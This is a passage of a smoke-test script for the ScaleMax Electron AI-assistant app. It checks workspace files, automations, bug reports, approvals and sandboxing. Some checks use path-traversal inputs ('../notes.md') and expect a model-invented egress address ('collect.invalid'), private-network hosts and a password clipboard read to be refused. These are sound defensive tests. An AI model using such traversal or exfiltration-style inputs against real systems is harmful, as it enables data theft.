      const schedule = document.querySelector('#automation-schedule');
      schedule.value = 'weekly';
      schedule.dispatchEvent(new Event('change', { bubbles: true }));
      setValue('#automation-time', '09:00');
      setValue('#automation-weekday', '3');
      document.querySelector('#automation-form').dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
      await new Promise((resolve) => setTimeout(resolve, 300));
      const stored = await api.store.get('automations');
      const last = Array.isArray(stored) ? stored[stored.length - 1] : null;
      return {
        count: Array.isArray(stored) ? stored.length : 0,
        name: last ? last.name : null,
        schedule: last ? last.schedule : null,
        dayOfWeek: last ? last.dayOfWeek : null,
        schemaVersion: last ? last.schemaVersion : null,
        hasNextRun: Boolean(last && Number.isFinite(last.nextRun) && last.nextRun > Date.now()),
        rendered: document.querySelectorAll('#automation-list .automation-item').length,
      };
    })()`);
  } catch (error) {
    errors.push(`automation check failed: ${error.message}`);
  }

  // Workspace round-trip against a throwaway folder.
  let workspace = null;
  const wsDir = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-ws-'));
  fs.writeFileSync(path.join(wsDir, 'hello.txt'), 'hello world');
  fs.writeFileSync(path.join(wsDir, 'dot.png'), Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64'));
  try {
    workspace = await win.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI;
      const selected = await api.workspace.select(${JSON.stringify(wsDir)});
      if (!selected || !selected.ok) return { error: selected?.error?.message || 'select failed' };
      // Every request about files names its folder and its chat (lib/chat-folders.cjs).
      const here = { folder: selected.data.root, chat: 'smoke-chat' };
      const listed = await api.workspace.list('', here);
      const read = await api.workspace.read('hello.txt', here);
      const nameless = await api.workspace.read('hello.txt');
      if (!read || !read.ok) return { error: read?.error?.message || 'read failed' };
      const written = await api.workspace.write({ ...here, path: 'hello.txt', content: 'updated content', revision: read.data.revision });
      const after = await api.workspace.read('hello.txt', here);
      const git = await api.workspace.gitStatus(here);
      const terminal = await api.workspace.run({ ...here, command: ${JSON.stringify(process.platform === 'win32' ? 'echo terminal-ok' : 'printf terminal-ok')} });
      const { default: app } = await import('./app.js');
      await app.openWorkspaceAt(${JSON.stringify(wsDir)});
      await app.openFile('hello.txt');
      const tabs = document.querySelectorAll('#editor-tabs .ws-tab').length;
      const title = document.querySelector('#editor-title')?.textContent;
      // Files (lib/file-actions.cjs): what is inside the folder is known, nothing outside it; a
      // picture opens as itself, through scalemax-media and the page's own content policy.
      const info = await api.files.info({ folder: here.folder, paths: ['hello.txt', '../', 'nope.txt'] });
      const made = await api.files.newFile({ path: 'new.md' }, here);
      const renamed = await api.files.rename({ from: 'new.md', to: 'notes.md' }, here);
      const escaped = await api.files.rename({ from: 'notes.md', to: '../notes.md' }, here);
      await app.openFile('dot.png');
      for (let i = 0; i < 50 && !document.querySelector('#editor-preview img')?.naturalWidth; i += 1) await new Promise((resolve) => setTimeout(resolve, 100));
      return {
        filesOk: Boolean(info?.ok && info.data.files.map((file) => file.exists).join() === 'true,false,false' && made?.ok && renamed?.ok && escaped?.ok === false && nameless?.error?.code === 'NO_FOLDER'),
        picture: document.querySelector('#editor-preview img')?.naturalWidth || 0,
        uiTabs: tabs,
        uiTitle: title,
        root: selected.data.root,
        names: (listed.data.files || []).map((f) => f.name),
        before: read.data.content,
        wrote: Boolean(written && written.ok),
        after: after && after.ok ? after.data.content : null,
        gitOk: Boolean(git && git.ok),
        terminalOk: Boolean(terminal && terminal.ok && terminal.data && String(terminal.data.stdout).includes('terminal-ok')),
        terminalExit: terminal && terminal.ok ? terminal.data.exitCode : null,
      };
    })()`);
  } catch (error) {
    errors.push(`workspace check failed: ${error.message}`);
  }
  // Documents and a web page in frames of their own (lib/page-frames.cjs), in that folder.
  let framed = null;
  try {
    framed = await runFrameChecks(win, wsDir);
  } catch (error) {
    errors.push(`frame check failed: ${error.message}`);
  }
  removeDir(wsDir);

  // Opt-in live check against the real ScaleMax API. The key is supplied by the
  // environment and never stored in the repository.
  let live = null;
  const liveKey = process.env.SCALEMAX_LIVE_KEY;
  if (liveKey) {
    try {
      live = await win.webContents.executeJavaScript(`(async () => {
        const api = window.scalemaxAPI;
        const key = ${JSON.stringify(liveKey)};
        const preferred = ${JSON.stringify(process.env.SCALEMAX_LIVE_MODEL || '')};
        const found = await api.provider.discover({ kind: 'scalemax', apiKey: key });
        if (!found || !found.ok) return { error: found?.error?.message || 'discover failed' };
        const models = found.data.models || [];
        const wanted = preferred ? models.find((model) => model.id === preferred) : null;
        const flash = models.find((model) => model.available !== false && /deepseek.*flash/i.test(model.id));
        const first = wanted || flash || models.find((model) => model.available !== false) || models[0];
        if (!first) return { error: 'no models returned' };
        const saved = await api.provider.save({
          kind: 'scalemax',
          baseUrl: found.data.baseUrl,
          model: first.id,
          enabledModels: models.map((model) => model.id).slice(0, 3),
          models,
          apiKey: key,
        });
        if (!saved || !saved.ok) return { error: saved?.error?.message || 'save failed' };
        const sent = await api.provider.send({
          requestId: 'live-' + Date.now(),
          messages: [{ role: 'user', content: 'Reply with exactly: OK' }],
        });
        // The real API streams: a longer answer arrives in many pieces. The prompt is new every
        // run: the API answers a prompt it has seen before from a cache, in one piece.
        const countId = 'live-count-' + Date.now();
        const phases = [];
        const offCount = api.provider.onProgress((event) => { if (event && event.requestId === countId) phases.push(event.phase); });
        const approvalsSeen = [];
        const offApprovals = api.approvals.onRequest((request) => approvalsSeen.push(request.toolName));
        const permissionNow = (await api.store.get('settings') || {}).permission || '(none)';
        // Coding mode has no computer tools, and the prompt asks for no tools: the check must
        // never touch the clipboard or the web of the machine it runs on.
        const counted = await api.provider.send({
          requestId: countId,
          mode: 'coding',
          messages: [{ role: 'user', content: 'Without using any tools, write the answer directly in your reply: count from 1 to 80 in words (one, two, ...), separated by commas, then write the code '
            + countId + '. Nothing else.' }],
        });
        offCount();
        offApprovals();
        await api.provider.clear();
        const meta = await api.provider.get();
        return {
          baseUrl: found.data.baseUrl,
          modelCount: models.length,
          chosen: first.id,
          configured: saved.data.configured,
          enabledCount: saved.data.enabledModels ? saved.data.enabledModels.length : 0,
          reply: sent && sent.ok ? sent.data.text : null,
          countText: counted && counted.ok ? counted.data.text.slice(-160) : (counted && counted.error ? counted.error.message : null),
          countTools: counted && counted.ok ? (counted.data.toolCalls || []).map((call) => call.server + '.' + call.tool + ':' + call.ok + ':' + String(call.preview).slice(0, 80)) : null,
          countHasEighty: Boolean(counted && counted.ok && /eighty/i.test(counted.data.text)),
          approvalsSeen,
          permissionNow,
          countDeltas: phases.filter((phase) => phase === 'delta' || phase === 'text-set').length,
          sendError: sent && !sent.ok ? sent.error.message : null,
          cleared: meta && meta.ok ? meta.data.configured : null,
        };
      })()`);
    } catch (error) {
      errors.push(`live check failed: ${error.message}`);
    }
  }

  // Report a bug: the card shows (main answers from a stub in the smoke run), the dialog opens,
  // Send report waits for 10 characters, a refused send keeps the text and says why, and a sent
  // one closes it with the thank-you toast.
  let report = null;
  try {
    report = await win.webContents.executeJavaScript(`(async () => {
      const until = async (test, ms) => {
        const end = Date.now() + ms;
        while (Date.now() < end) { if (test()) return true; await new Promise((resolve) => setTimeout(resolve, 50)); }
        return Boolean(test());
      };
      const info = await window.scalemaxAPI.report.get();
      const card = document.querySelector('#report-card');
      const cardShown = await until(() => !card.hidden, 3000);
      const cardText = document.querySelector('#report-dialog-desc').textContent;
      document.querySelector('#report-open').click();
      const dialog = document.querySelector('#report-dialog');
      const opened = dialog.open;
      const input = document.querySelector('#report-message');
      const send = document.querySelector('#report-send');
      input.value = 'short';
      input.dispatchEvent(new Event('input', { bubbles: true }));
      const shortDisabled = send.disabled;
      // Main's stub refuses a message with "smoke-limit" in it, as the relay refuses a 4th report.
      const kept = 'smoke-limit: this text stays in the box.';
      input.value = kept;
      input.dispatchEvent(new Event('input', { bubbles: true }));
      send.click();
      const refusedShown = await until(() => !document.querySelector('#report-error').hidden, 4000);
      const refusedText = document.querySelector('#report-error').textContent;
      const textKept = input.value === kept && dialog.open;
      input.value = 'The smoke check found a bug.';
      input.dispatchEvent(new Event('input', { bubbles: true }));
      const count = document.querySelector('#report-count').textContent;
      const longEnabled = !send.disabled;
      send.click();
      const toasted = await until(() => /^Report sent\\. Thank you\\. You can send 2 more today\\.$/.test(document.querySelector('#toast')?.textContent || ''), 4000);
      const closed = !dialog.open;
      // Search, by its keys: "bug" lists Report a bug, which opens the dialog.
      const { default: app } = await import('./app.js');
      app.switchView('chat');
      const mac = document.documentElement.dataset.platform === 'mac';
      document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'k', code: 'KeyK', metaKey: mac, ctrlKey: !mac, bubbles: true, cancelable: true }));
      const search = document.querySelector('#search-input');
      search.value = 'bug';
      search.dispatchEvent(new Event('input', { bubbles: true }));
      const found = await until(() => Boolean(document.querySelector('.search-result[data-resource-kind="action"]')), 2000);
      document.querySelector('.search-result[data-resource-kind="action"]')?.click();
      const fromSearch = await until(() => dialog.open, 2000);
      dialog.close();
      // /bug with words: the dialog opens with them in its box, and nothing goes to the model.
      // Sent with Enter, as the @-mention flow does: Enter calls handleSend whether or not Send
      // is enabled, so this does not depend on which folder and model the run has left open.
      const chatTask = app.currentTask();
      const messagesBefore = chatTask.messages.length;
      const chat = document.querySelector('#chat-input');
      chat.value = '/bug Typed after the slash command.';
      chat.dispatchEvent(new Event('input', { bubbles: true }));
      chat.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      const fromSlash = await until(() => dialog.open, 2000);
      const slashText = input.value;
      const chatCleared = chat.value === '';
      // A message that was sent after all is added after a few awaits in handleSend: give it time.
      await new Promise((resolve) => setTimeout(resolve, 500));
      const noMessage = chatTask.messages.length === messagesBefore;
      dialog.close();
      return { info: info && info.ok ? info.data : null, cardShown, cardText, opened, shortDisabled, refusedShown, refusedText, textKept, longEnabled, count, toasted, closed,
        found, fromSearch, fromSlash, slashText, chatCleared, noMessage };
    })()`);
  } catch (error) {
    errors.push(`report check failed: ${error.message}`);
  }

  // The feature checks' values (runFeatureChecks): one object per section.
  const feature = (name) => (features && features.values && features.values[name]) || {};
  // The calls of a reply after the one that switched the add-on on (STUB_ADD_ONS).
  const afterAddOn = (list) => (list[0]?.tool === 'use_addon' && list[0].ok ? list.slice(1) : []);
  const workingTools = typeof e2e?.modeTools?.working === 'string' && e2e.modeTools.working.startsWith('tools: ') ? e2e.modeTools.working.slice(7).split(',') : [];
  const checks = probe ? {
    hasBridge: probe.hasBridge,
    // Report a bug: card, dialog and a send through main's stub (src/report-ui.js, lib/bug-report.cjs).
    bugReport: Boolean(report && report.info && report.info.available === true && report.cardShown
      && /^Goes to the developer with the app's version and your system \(.+\)\. No files, chats or keys\. Up to 3 a day\.$/.test(report.cardText)
      && report.refusedShown && /^You've sent 3 reports today\. You can send another (tomorrow )?after .+\.$/.test(report.refusedText) && report.textKept
      && report.opened && report.shortDisabled && report.longEnabled && report.count === '28 / 2,000' && report.toasted && report.closed
      && report.found && report.fromSearch && report.fromSlash
      && report.slashText === 'Typed after the slash command.' && report.chatCleared && report.noMessage),
    reservedKeysHidden: probe.reservedHidden,
    providerMethods: probe.providerMethods.length === 15,
    mediaApi: probe.mediaMethods.length === 11 && probe.contextControls === true,
    approvalApi: probe.approvalMethods.length === 3,
    checkpointApi: probe.checkpointMethods.length === 5,
    jobsApi: probe.jobMethods.length === 6 && probe.commandSettings === true,
    conversationSettings: probe.conversationSettings === true,
    composerControls: probe.composerControls === true && probe.attachIsIcon === true,
    permissionDefaultBasic: probe.permissionLabel === 'Build',
    workspaceApi: probe.workspaceMethods.length === 10,
    dialogApi: probe.dialogMethods.length === 2,
    connectorApi: probe.connectorMethods.length === 15,
    mcpApi: probe.mcpMethods.length === 11,
    automationApi: probe.automationMethods.length === 4 && probe.automationControls === true,
    providerGetOk: probe.providerGetOk,
    providerConfiguredFalse: probe.providerConfigured,
    cancelOk: probe.cancelOk,
    // The seeded task is empty and has no folder yet, so the task list starts empty.
    taskListStartsEmpty: probe.taskCount === '0',
    versionLoaded: probe.version === require('../package.json').version,
    chatInputEnabled: probe.chatInputDisabled === false,
    // No chat without a model and a folder: the first screen has the message box and asks for both.
    sendNeedsFolder: probe.sendDisabledAfterTyping === true && probe.folderAskedFor === true,
    waysToConnect: probe.waysToConnect === 'Ways to connect ScaleMax key Starts with sm_live_ Paste a key Your own endpoint Address, key and model ID Set up',
    views: probe.views === 'view-home,view-chat,view-connectors,view-automation,view-more',
    communityCards: probe.communityCards === 7,
    schedulerStatusText: typeof probe.schedulerStatus === 'string' && probe.schedulerStatus.length > 0,
    themeApplied: probe.theme === 'light' || probe.theme === 'dark',
    e2eSaveConfigured: Boolean(e2e && e2e.saveConfigured),
    e2eTestModels: Boolean(e2e && e2e.testOk && Array.isArray(e2e.testModels) && e2e.testModels.includes('smoke-model')),
    e2eSendText: Boolean(e2e && e2e.sendText === 'pong'),
    e2eUiReply: Boolean(e2e && Array.isArray(e2e.uiReplies) && e2e.uiReplies.includes('pong')),
    connectorSaved: Boolean(e2e && e2e.connectorSaved),
    connectorListed: Boolean(e2e && e2e.connectorListed),
    connectorHintSafe: Boolean(e2e && e2e.connectorHintSafe),
    connectorRemoved: Boolean(e2e && e2e.connectorRemoved),
    mcpStdioTools: Boolean(e2e && Array.isArray(e2e.mcpTools) && e2e.mcpTools.includes('echo') && e2e.mcpTools.includes('add')),
    mcpSecretHidden: Boolean(e2e && e2e.mcpSecretHidden),
    toolLoopReply: Boolean(e2e && e2e.toolChatText === 'tool said: smoke-echo'
      && Array.isArray(e2e.toolChatCalls) && afterAddOn(e2e.toolChatCalls).length === 1 && afterAddOn(e2e.toolChatCalls)[0].ok === true),
    manualApprovalAllow: Boolean(e2e && e2e.approvalShown && /echo on Smoke tools/.test(e2e.approvalTitle)
      && Array.isArray(e2e.approvedCalls) && afterAddOn(e2e.approvedCalls).length === 1 && afterAddOn(e2e.approvedCalls)[0].ok === true
      && e2e.approvedText === 'tool said: smoke-echo'),
    workspaceFolderPrompt: Boolean(e2e && e2e.wsNoFolderText === 'folder: none' && e2e.wsSelected
      && e2e.wsFolderText === `folder: ${path.basename(wsToolsDir)}`),
    workspaceToolLoop: Boolean(e2e && typeof e2e.wsToolText === 'string' && e2e.wsToolText.startsWith('tool said: ')
      && e2e.wsToolText.includes('smoke-note.txt') && Array.isArray(e2e.wsToolCalls) && e2e.wsToolCalls.length === 1
      && e2e.wsToolCalls[0].server === 'Workspace' && e2e.wsToolCalls[0].tool === 'list_files' && e2e.wsToolCalls[0].ok === true),
    failedToolUsageRetained: Boolean(e2e && e2e.failedUsage && e2e.failedUsage.costStatus === 'incomplete'
      && e2e.failedUsage.usage && e2e.failedUsage.usage.totalTokens === 18 && e2e.failedUsage.costMicroUsd === 24),
    // Nothing is written into the folder by itself: only /init makes the notes.
    noNotesByItself: Boolean(e2e && e2e.uiNotice === '' && e2e.wsNotesFirst === null && e2e.wsNotesSecond === null && wsNotesOnDisk === null),
    uiNeedsFolder: Boolean(e2e && e2e.uiSendBlockedNoFolder === true),
    taskFolderLocked: Boolean(e2e && e2e.uiTaskFolder === wsToolsDir && e2e.uiChipLocked === true && e2e.uiGroupHasTask === true),
    folderNotOpenedRefused: Boolean(e2e && e2e.mismatchCode === 'FOLDER_NOT_OPENED' && e2e.matchedText === 'pong'),
    // The reply streams: many pieces, together the whole answer.
    streamingDeltas: Boolean(e2e && e2e.streamPieces >= 5 && e2e.streamText === SLOW_TEXT && e2e.streamedText === SLOW_TEXT),
    // Two requests in two folders at once: each answers from its own folder, the fast one first.
    parallelFolders: Boolean(e2e && Array.isArray(e2e.parTexts) && e2e.parTexts[0] === `folder: ${path.basename(parDirA)}`
      && e2e.parTexts[1] === `folder: ${path.basename(parDirB)}` && e2e.parOrder === true),
    // In the window: task A streams (spinner in the sidebar) while task B in another folder answers.
    parallelTasksUi: Boolean(e2e && e2e.uiLiveText && e2e.uiSpinner && e2e.uiTaskBText === `folder: ${path.basename(parDirB)}`
      && e2e.uiARunningMeanwhile === true && e2e.uiTaskAText === SLOW_TEXT && e2e.uiUnreadDot && e2e.uiTaskAFolder === parDirA),
    // A command's output shows while it runs; the answer keeps its steps and the output.
    liveToolSteps: Boolean(e2e && e2e.uiLiveOutput && typeof e2e.uiRunText === 'string' && e2e.uiRunText.includes('smoke-run-asmoke-run-b')
      && e2e.uiApprovalSummary.includes(`the folder "${path.basename(parDirB)}"`)
      && /^(Thought \d+ s, r|R)an a command/.test(e2e.uiStepsSummary) && e2e.uiStepOutput.includes('smoke-run-b')),
    // Stop keeps the text written so far, marked as stopped.
    stopKeepsPartial: Boolean(e2e && typeof e2e.stoppedText === 'string' && e2e.stoppedText.length > 0
      && e2e.stoppedText.length < SLOW_TEXT.length && SLOW_TEXT.startsWith(e2e.stoppedText) && /Stopped/.test(e2e.stoppedNotice)
      && e2e.stoppedInterrupted === 'stopped'),
    // The next request carries the stopped reply's text and a note from ScaleMax after it.
    // The next request carries notes after the reply whose file was undone and the stopped one.
    stoppedHistoryNote: Boolean(e2e && e2e.historyText === 'history: user,assistant,user,assistant,user,assistant,user(note),user,assistant,user(note),user'),
    // A reply's changes: a card lists them, the review shows the diff, undo puts a file back,
    // an undo after a hand edit is refused, and keep ends the choice; all kept with the task.
    changesCard: Boolean(e2e && e2e.cardSummary === '2 files changed · +2 \u22121'
      && Array.isArray(e2e.cardRows) && e2e.cardRows.join(',') === 'made/new.md:New,b-note.txt:Edited'),
    changesReview: Boolean(e2e && Array.isArray(e2e.reviewLines) && e2e.reviewLines.includes('line one')
      && e2e.reviewLines.includes('\u2212line two') && e2e.reviewLines.includes('+line 2')),
    changesUndo: Boolean(e2e && e2e.afterUndo === 'line one\nline two\n' && e2e.reviewStateAfterUndo === true),
    changesUndoRefused: Boolean(e2e && /changed since this reply/.test(e2e.refusedToast || '') && e2e.newAfterRefusal === 'edited by hand\n'),
    changesKept: Boolean(e2e && e2e.storedChanges === 'made/new.md:kept,b-note.txt:undone'),
    undoWaitsForReplies: Boolean(e2e && e2e.busyUndoCode === 'FOLDER_BUSY'),
    // A reply that fails part way keeps its text, with the provider's reason under it.
    failedKeepsPartial: Boolean(e2e && e2e.failedText === 'Partial answer before the failure.' && /The model is busy right now/.test(e2e.failedNotice)),
    // Stop that reaches main before the tool loop started still stops the reply.
    earlyStop: Boolean(e2e && e2e.earlyCancel && e2e.earlyCancel.ok && e2e.earlyCancel.data === true && e2e.earlyCode === 'CANCELLED'),
    // Deleting a working task stops its reply in main and posts nothing afterwards.
    deleteStopsReply: Boolean(e2e && e2e.deletedGone && e2e.deletedStillInMain && e2e.deletedStillInMain.ok
      && e2e.deletedStillInMain.data === false && !/no longer exists/.test(e2e.toastAfterDelete || '')),
    // A background command: started by the model (in the sandbox, after the prompt said so), it
    // outlives the reply; the window shows it, its output and what is typed into it, and stops it.
    backgroundJob: Boolean(e2e && /Background command j\d+: echo job-ready/.test(e2e.jobText) && /running for/.test(e2e.jobText)
      && (!SANDBOXED || /in the sandbox/.test(e2e.jobText)) && /job-ready/.test(e2e.jobText) && e2e.jobListedCount >= 1
      && /keeps running in the background/.test(e2e.jobApproval) && (SANDBOXED ? /It runs in the sandbox/ : /no sandbox/).test(e2e.jobApproval)),
    jobsWindow: Boolean(e2e && e2e.jobBar && e2e.jobDialogOutput && (!SANDBOXED || /in the sandbox/.test(e2e.jobWhere)) && e2e.jobTyped
      && e2e.jobStopped && /^Stopped/.test(e2e.jobStateText) && e2e.jobInputOff && e2e.jobBarGone),
    // In the sandbox a command cannot read ScaleMax's data, and the model hears what it allows.
    // The sandbox is macOS's (reading the app data: "Operation not permitted") and Linux's (a
    // write outside the project: "Read-only file system", and nothing written): elsewhere
    // (Windows) there is none to refuse or to leave.
    ...(SANDBOXED ? {
      sandboxRefusal: Boolean(e2e && (process.platform === 'linux' ? /read-only file system/i : /operation not permitted/i).test(e2e.refusalText)
        && /sandbox: false/.test(e2e.refusalText) && !fs.existsSync(SMOKE_REFUSED)),
      // Leaving the sandbox asks even in Bypass, one call at a time, and then works.
      unsandboxedAsks: Boolean(e2e && e2e.outsideAsked && e2e.outsideTitle === 'Run this command outside the sandbox?'
        && /outside the sandbox/i.test(e2e.outsideSummary) && e2e.outsideAllHidden && /outside-ok/.test(e2e.outsideText)),
    } : {}),
    // Usage/provider cost persist on a reply; exact /compact never becomes a user/model prompt,
    // and automatic compaction uses the published context limit before a normal send.
    usageAndCompaction: Boolean(e2e && e2e.manualCompacted && e2e.slashNotSaved && /^Stub summary:/.test(e2e.manualSummary)
      && e2e.manualMetric && e2e.manualMetric.costStatus === 'priced' && e2e.automaticCompacted
      && e2e.automaticText === 'compact context: true:false' && e2e.replyMetric && e2e.replyMetric.costStatus === 'priced'
      && /^12 in · 6 out/.test(e2e.metricsUi) && !/\$/.test(e2e.metricsUi + e2e.usageText) && e2e.headerContext === '18 of 6.8k context'
      && e2e.headerPriceHidden && /Older messages were summarised\. Next time at 6\.8k\./.test(e2e.usageText) && e2e.overLimitSent === true),
    specApi: probe.specMethods.length === 3 && probe.specsControls === true,
    gitFlowApi: probe.gitMethods.length === 10 && probe.worktreeMethods.length === 5 && probe.sessionMethods.length === 1 && probe.gitFlowControls === true,
    filesApi: probe.filesMethods.length === 16,
    pagesApi: probe.pagesMethods.length === 8 && probe.folderMethods.length === 3,
    slashApi: probe.slashMethods.length === 2 && probe.mentionMethods.length === 1 && probe.slashControls === true,
    hooksApi: probe.hookMethods.length === 3,
    // An MCP server's own read-only label is a claim until the user trusts the server.
    mcpLabelsUntrusted: Boolean(e2e && e2e.untrustedAsked && /cannot check that/.test(e2e.untrustedSummary)
      && e2e.untrustedText === 'tool said: smoke-echo' && e2e.mcpTrustedFlag),
    // A page on an address the model made up asks first (with "Allow this site"), and denied, it
    // never opens; a hidden spelling of this machine is refused by the address guard.
    egressAsks: Boolean(e2e && e2e.egressAsked && e2e.egressTitle === 'Open an address on collect.invalid?'
      && e2e.egressAllowShown && e2e.egressAllowLabel === 'Allow collect.invalid in this reply'
      && /^egress said: Error: the user denied/.test(e2e.egressText || '')),
    addressGuard: Boolean(e2e && e2e.localAsked === false && /^local said: Error: .*private network/.test(e2e.localText || '')),
    clipboardAsks: Boolean(e2e && e2e.clipboardAsked && /password/.test(e2e.clipboardSummary)
      && /^clipboard said: Error: the user denied/.test(e2e.clipboardText || '')),
    webPermissionsDenied: Boolean(e2e && e2e.notificationPermission === 'denied' && e2e.microphone === 'refused'),
    voiceNeedsScaleMax: Boolean(e2e && e2e.voice === 'NO_KEY|true|true|true'),
    attachedFiles: Boolean(e2e && e2e.attachments === 'smoke file words|true|true'),
    untrustedSenderRefused: Boolean(foreign && foreign.providerCode === 'UNTRUSTED_SENDER' && foreign.storeValue === null
      && foreign.storeWritten === false),
    // The model writes requirements, design and tasks as project files and ticks a task off; the
    // documents land in the reply's changes like any other edit.
    specWriting: Boolean(e2e && e2e.specAnswered && e2e.specToolCalls === 'use_addon:ok,spec_write:ok,spec_write:ok,spec_write:ok,spec_task:ok'
      && e2e.specReplyChanges === '.scalemax/specs/offline-sync/design.md,.scalemax/specs/offline-sync/requirements.md,.scalemax/specs/offline-sync/tasks.md'
      && typeof specDocsOnDisk === 'string' && specDocsOnDisk === 'design.md,requirements.md,tasks.md'
      && typeof specTasksOnDisk === 'string' && specTasksOnDisk.includes('- [x] Add the queue')),
    // The window: a chip that counts the open tasks, the three documents, and a task the user
    // ticks off themselves (which is a change to their own file).
    specsWindow: Boolean(e2e && e2e.specChipShown && e2e.specDialogOpen && e2e.specListed === 'offline-sync'
      && e2e.specChipLabel === 'Specs · 1 · 2 open' && e2e.specTabLabels === 'Requirements,Design,Tasks'
      && e2e.specTabsMissing === 0 && e2e.specProgressBefore === '1/3 tasks done' && e2e.specRequirementsShown
      && e2e.specTaskRows === 'xAdd the queue|-Flush it on reconnect|-Retry once'
      && e2e.specProgressAfter === '2/3 tasks done' && typeof specTasksOnDisk === 'string'
      && specTasksOnDisk.includes('- [x] Flush it on reconnect')
      && e2e.specDialogClosed && e2e.specDraftKept === true && e2e.specReopened === true
      && /Work through the open tasks of the "offline-sync" spec/.test(e2e.specWorkDraft)),
    // Plan permission changes nothing and never asks: the write is refused outright, not offered.
    planRefusesChanges: Boolean(e2e && e2e.planLabel === 'Plan' && e2e.planOfChat
      && e2e.planAnswered && e2e.planEverAsked === false && e2e.planToolCalls === 'write_file:failed'
      && e2e.planReplyChanged === false && e2e.planFileMissingBefore === true && e2e.planFlag === true
      && /Plan only/.test(e2e.planCardTitle)),
    // Neither a plan nor carrying it out writes project notes.
    planWritesNoNotes: Boolean(e2e && e2e.planNoNotesWhilePlanning === true && e2e.planNoticeAfterPlan === ''
      && e2e.planNotesAfterRun === false),
    // "Run this plan" puts the permission back where it was before planning, so Basic asks once,
    // and then the plan is really carried out.
    planRunsAfterwards: Boolean(e2e && e2e.planRunAsked && e2e.planRunPermission === 'Build' && e2e.planRan
      && e2e.planFileAfter === 'planned line\n' && plannedOnDisk === true),
    // An overloaded first try (503) is tried again once, and the user just gets the answer.
    retriesOverload: Boolean(e2e && e2e.retryText === 'pong' && stubCounters.failOnce === 2),
    // An answer cut off at the output limit is continued, and the two parts are one answer.
    continuesCutAnswer: Boolean(e2e && e2e.continuedText === 'First half, second half.'),
    // The model's to-do list is kept with the reply and shown under it.
    todoList: Boolean(e2e && e2e.todoText === 'Listed.' && e2e.todoCount === 3 && e2e.todoUi === 'To do, 1 of 3 done'
      && e2e.todoRows === 3),
    // A pasted picture waits in the message box, goes to the model as an image part, and stays
    // with the sent message.
    pastedPicture: Boolean(e2e && e2e.pictureAdded && e2e.pictureText === 'saw picture: image/png' && e2e.pictureStored === 1
      && e2e.pictureShown >= 1 && e2e.pictureRowCleared),
    // That picture opens large, zooms, closes, and the focus goes back to it.
    pictureViewer: Boolean(e2e && e2e.viewerWorks === '1111'),
    // A big picture holds Send until it is added, then goes by itself: re-encoded, small, in a
    // request under the provider's 4 MB limit.
    bigPicture: Boolean(e2e && e2e.bigPictureBytes > 4 * 1024 * 1024 && e2e.bigSendHeld
      && e2e.bigPictureText === 'big picture: image/jpeg, small: true, request under 4 MB: true'),
    // A model that cannot read pictures: said clearly, and the task goes on without them.
    pictureRefusal: Boolean(e2e && e2e.refusalToastShown && /This model cannot read pictures/.test(e2e.refusalToast) && e2e.refusalRemembered
      && e2e.goOn === 'without pictures: true, noted: true' && e2e.repasteRefused),
    // "@" offers the folder's files; the one picked goes to the model as its contents, while the
    // saved message keeps just what the user typed.
    atMention: Boolean(e2e && e2e.mentionMenu && e2e.mentionOffered.split(',').includes('smoke-note.txt')
      && e2e.mentionValue === 'Look at @smoke-note.txt ' && e2e.mentionMenuClosed
      && e2e.mentionText === 'mention: smoke-note.txt=note' && e2e.mentionUserText === 'Look at @smoke-note.txt what does it say?'),
    modeToolSets: (() => {
      const sets = (e2e && e2e.modeTools) || {};
      const names = (value) => (typeof value === 'string' && value.startsWith('tools: ') ? value.slice(7).split(',') : []);
      const working = names(sets.working);
      const coding = names(sets.coding);
      const fallback = names(sets.nonsense);
      // One agent: the product words of older chats change nothing.
      return working.includes('web_search') && working.includes('workspace_edit') && working.includes('workspace_read')
        && coding.join(',') === working.join(',') && fallback.join(',') === working.join(',');
    })(),
    workspaceRemembered: Boolean(e2e && e2e.wsCurrent && e2e.wsCurrent.ok && e2e.wsCurrent.data.root === wsToolsDir
      && e2e.wsCurrent.data.recent.some((item) => item.path === wsToolsDir)),
    manualApprovalDeny: Boolean(e2e && Array.isArray(e2e.deniedCalls) && afterAddOn(e2e.deniedCalls).length === 1
      && afterAddOn(e2e.deniedCalls)[0].ok === false && /denied/.test(afterAddOn(e2e.deniedCalls)[0].preview) && e2e.approvalClosed),
    oauthSupported: Boolean(e2e && e2e.oauthSupported),
    oauthSecretHidden: Boolean(e2e && e2e.oauthSecretHidden),
    oauthNoLoopbackRefused: Boolean(e2e && e2e.oauthNoLoopbackRefused),
    oauthForgotten: Boolean(e2e && e2e.oauthForgotten),
    automationCreated: Boolean(automation && automation.count >= 1 && automation.schedule === 'weekly'
      && automation.dayOfWeek === 3 && automation.schemaVersion === 2 && automation.hasNextRun && automation.rendered >= 1),
    // --- The larger features (runFeatureChecks). ---
    // The bridge namespaces that work added (and updates), each with exactly its methods.
    repliesApi: probe.replyMethods === 'picture' && probe.pictureRefused === true && probe.latestButton === true,
    updatesApi: probe.updatesMethods.length === 5 && probe.updatesControls === true,
    googleApi: probe.googleMethods.length === 1,
    sandboxGuardApi: probe.sandboxGuardMethods.length === 6,
    skillsApi: probe.skillsMethods.length === 2 && probe.extensionControls === true,
    pluginsApi: probe.pluginsMethods.length === 10 && probe.extensionControls === true,
    browserApi: probe.browserMethods.length === 5 && probe.browserControls === true,
    backgroundApi: probe.backgroundMethods.length === 9 && probe.longTaskControls === true,
    newNamespacesExact: probe.newNamespaceSizes === 'updates:5,google:1,sandboxGuard:6,skills:2,plugins:10,browser:5,background:9',
    // Present only: the virtual machine's bridge namespace (exactly its 8 methods) and its
    // Settings section exist. Nothing here starts, sets up or uses a machine.
    vmPresent: probe.vmMethods.length === 8 && probe.vmSize === 8 && probe.vmControls === true,
    // The Connectors page and its bridge (exactly its 10 methods); the 40 connectors of this
    // computer are drawn under it.
    hubPresent: probe.hubMethods.length === 10 && probe.hubSize === 10 && probe.hubControls === true && probe.hubLocalCards === 18,
    // The window's own parts: its bridge (exactly 4 methods), its state, a right-click menu on its
    // page, and no balance asked for without a ScaleMax key.
